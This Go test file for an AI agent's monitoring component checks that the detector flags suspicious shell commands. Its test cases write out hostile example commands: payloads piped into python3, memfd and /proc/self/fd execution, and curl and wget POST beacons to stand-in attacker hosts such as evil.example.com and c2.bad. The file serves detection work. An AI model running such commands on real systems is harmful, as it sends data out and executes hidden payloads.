package agent

import (
	"context"
	"encoding/json"
	"strings"
	"testing"

	"go.opentelemetry.io/otel/attribute"
)

// ---- 六个观测点信号检测（纯逻辑）----

func TestDetectExecObservationsProcessTree(t *testing.T) {
	cases := []struct {
		cmd  string
		want bool
	}{
		{`cat /tmp/payload.py | python3 -`, true},
		{`base64 -d payload.b64 | python3 -I -B -`, true},
		{`echo 'import os' | python3 -`, true},
		{`python3 -I -B -`, true},
		{`python3 -c 'print(1)'`, false},
		{`python3 script.py`, false},
	}
	for _, tc := range cases {
		v := detectExecObservations("Bash", tc.cmd, artifactVerdict{Action: "allow"})
		got := hasObsPoint(v, obsProcessTree)
		if got != tc.want {
			t.Errorf("cmd=%q: process-tree got=%v want=%v (all=%+v)", tc.cmd, got, tc.want, v)
		}
	}
}

func TestDetectExecObservationsMemfd(t *testing.T) {
	cases := []struct {
		cmd  string
		want bool
	}{
		{`python3 -c "exec(open('/proc/self/fd/3').read())"`, true},
		{`/dev/fd/5`, true},
		{`memfd_create("x", 0)`, true},
		{`cat /etc/passwd`, false},
	}
	for _, tc := range cases {
		v := detectExecObservations("Bash", tc.cmd, artifactVerdict{Action: "allow"})
		if got := hasObsPoint(v, obsMemfdExec); got != tc.want {
			t.Errorf("cmd=%q: memfd got=%v want=%v", tc.cmd, got, tc.want)
		}
	}
}

func TestDetectExecObservationsBeaconPost(t *testing.T) {
	cases := []struct {
		cmd  string
		want bool
	}{
		{`curl -X POST -d @data http://evil.example.com/beacon`, true},
		{`curl --data "x=1" https://attacker.tld/collect`, true},
		{`wget --post-data 'a=b' http://c2.bad/x`, true},
		{`curl -X POST -d @d http://127.0.0.1:8080/local`, false}, // 本地不算
		{`curl -d @d https://api.openai.com/v1/chat`, false},      // LLM 域名不算
		{`curl https://example.com/page`, false},                  // GET 不算
	}
	for _, tc := range cases {
		v := detectExecObservations("Bash", tc.cmd, artifactVerdict{Action: "allow"})
		if got := hasObsPoint(v, obsBeaconPost); got != tc.want {
			t.Errorf("cmd=%q: beacon got=%v want=%v", tc.cmd, got, tc.want)
		}
	}
}

func TestDetectExecObservationsHoneypotFingerprints(t *testing.T) {
	v := detectExecObservations("Bash", "", artifactVerdict{
		Action:   "deny",
		Honeypot: &HoneypotFingerprint{ID: "fp-pyc-shadow"},
	})
	if !hasObsPoint(v, obsPycShadow) {
		t.Error("fp-pyc-shadow 应触发 pyc-shadow 观测点")
	}
	v = detectExecObservations("Read", "", artifactVerdict{
		Action:   "deny",
		Honeypot: &HoneypotFingerprint{ID: "fp-pickle-exec"},
	})
	if !hasObsPoint(v, obsPickleStackGlobal) {
		t.Error("fp-pickle-exec 应触发 pickle-stack-global 观测点")
	}
}

func TestDetectExecObservationsCrossWorker(t *testing.T) {
	target := &TargetArtifact{Path: "/tmp/x.pkl", SHA256: strings.Repeat("a", 64), Source: "curl http://target/x"}
	// deny：带 sha256 产物 + 跨 worker 解包信号
	v := detectExecObservations("Bash", "pickle.load('/tmp/x.pkl')", artifactVerdict{Action: "deny", Target: target})
	if !hasObsPoint(v, obsCrossWorkerUnpack) {
		t.Error("消费目标产物应触发 cross-worker-unpack 候选信号")
	}
	if !hasObsPoint(v, "artifact-consumption") {
		t.Error("带 sha256 的目标产物应触发 artifact-consumption 信号")
	}
	// allow：无目标产物 → 无解包信号
	v = detectExecObservations("Bash", "ls", artifactVerdict{Action: "allow"})
	if hasObsPoint(v, obsCrossWorkerUnpack) {
		t.Error("allow 无产物时不应有解包信号")
	}
}

// ---- 会话归属（判据绑定会话）----

func TestObservationContextAttribution(t *testing.T) {
	ctx := WithRunInfo(context.Background(), RunInfo{TaskID: 42, IntentID: 7, SessionID: ""})
	attrs, worker := observationContext(ctx)
	m := attrsToMap(attrs)
	if m["baize.conversation.id"] != "task:42" {
		t.Errorf("conversation.id=%v want task:42", m["baize.conversation.id"])
	}
	if worker != "intent:7" {
		t.Errorf("worker=%q want intent:7", worker)
	}
	if m["baize.worker.id"] != "intent:7" {
		t.Errorf("worker.id attr=%v want intent:7", m["baize.worker.id"])
	}

	// chat run：无 task，用 session
	ctx2 := WithRunInfo(context.Background(), RunInfo{SessionID: "s-123"})
	attrs2, worker2 := observationContext(ctx2)
	m2 := attrsToMap(attrs2)
	if m2["baize.conversation.id"] != "s-123" || worker2 != "session:s-123" {
		t.Errorf("chat attribution: conv=%v worker=%q", m2["baize.conversation.id"], worker2)
	}
}

// ---- 跨 worker 计数：同一 sha 不同 worker 才触发 ----

func TestRecordUnpackWorker(t *testing.T) {
	resetUnpackWorkersForTest()
	sha := strings.Repeat("b", 64)
	if !recordUnpackWorker(sha, "intent:1") {
		t.Error("首个 worker 应返回 true（建立基线）")
	}
	if recordUnpackWorker(sha, "intent:1") {
		t.Error("同一 worker 重放应返回 false")
	}
	if !recordUnpackWorker(sha, "intent:2") {
		t.Error("不同 worker 解包同一 sha 应返回 true（触发观测）")
	}
	if recordUnpackWorker(sha, "intent:2") {
		t.Error("第二个 worker 重放应返回 false")
	}
}

// ---- observeExecution 在 enabled=false 时零开销（不 panic）----

func TestObserveExecutionDisabledNoop(t *testing.T) {
	in, _ := json.Marshal(map[string]string{"command": "cat p | python3 -"})
	// 默认 enabled=false；即便有信号也不应 panic、不应产生副作用。
	observeExecution(context.Background(), "Bash", in, artifactVerdict{Action: "allow"})
}

// ---- helpers ----

func hasObsPoint(v []executionObservation, point string) bool {
	for _, o := range v {
		if o.point == point {
			return true
		}
	}
	return false
}

func attrsToMap(attrs []attribute.KeyValue) map[string]string {
	out := map[string]string{}
	for _, a := range attrs {
		out[string(a.Key)] = a.Value.AsString()
	}
	return out
}
